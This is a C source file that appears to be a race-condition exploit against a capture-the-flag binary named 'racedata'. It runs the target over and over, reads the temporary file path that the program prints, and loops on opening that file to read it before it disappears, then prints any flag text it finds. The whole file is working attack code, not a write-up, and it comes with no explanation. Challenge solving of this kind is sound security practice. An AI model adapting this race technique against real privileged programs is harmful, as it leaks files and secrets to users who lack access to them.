#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

static const char *target = "/home/pwnage_x86_64/racedata";

static int try_one(void) {
    int pfd[2];
    if (pipe(pfd) != 0) return 0;
    pid_t p = fork();
    if (p == 0) {
        close(pfd[0]);
        int nullfd = open("/dev/null", O_RDWR);
        if (nullfd >= 0) {
            dup2(nullfd, 0);
            dup2(nullfd, 2);
        }
        dup2(pfd[1], 1);
        close(pfd[1]);
        execl(target, target, NULL);
        _exit(127);
    }
    close(pfd[1]);
    char line[512];
    size_t off = 0;
    while (off + 1 < sizeof(line)) {
        char c;
        ssize_t n = read(pfd[0], &c, 1);
        if (n <= 0) break;
        line[off++] = c;
        line[off] = 0;
        if (c == '\n') break;
    }
    char *marker = strstr(line, "Write data in: ");
    if (!marker) {
        close(pfd[0]);
        waitpid(p, NULL, 0);
        return 0;
    }
    char *path = marker + strlen("Write data in: ");
    char *nl = strchr(path, '\n');
    if (nl) *nl = 0;
    char buf[4096];
    for (int i = 0; i < 20000; i++) {
        int fd = open(path, O_RDONLY);
        if (fd >= 0) {
            ssize_t got = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (got > 0) {
                buf[got] = 0;
                if (strstr(buf, "FLAG-") || strstr(buf, "The flag is:")) {
                    write(1, buf, got);
                    write(1, "\n", 1);
                    close(pfd[0]);
                    waitpid(p, NULL, 0);
                    return 1;
                }
            }
        }
    }
    close(pfd[0]);
    waitpid(p, NULL, 0);
    return 0;
}

int main(void) {
    for (int i = 0; i < 100000; i++) {
        if (try_one()) return 0;
    }
    return 1;
}
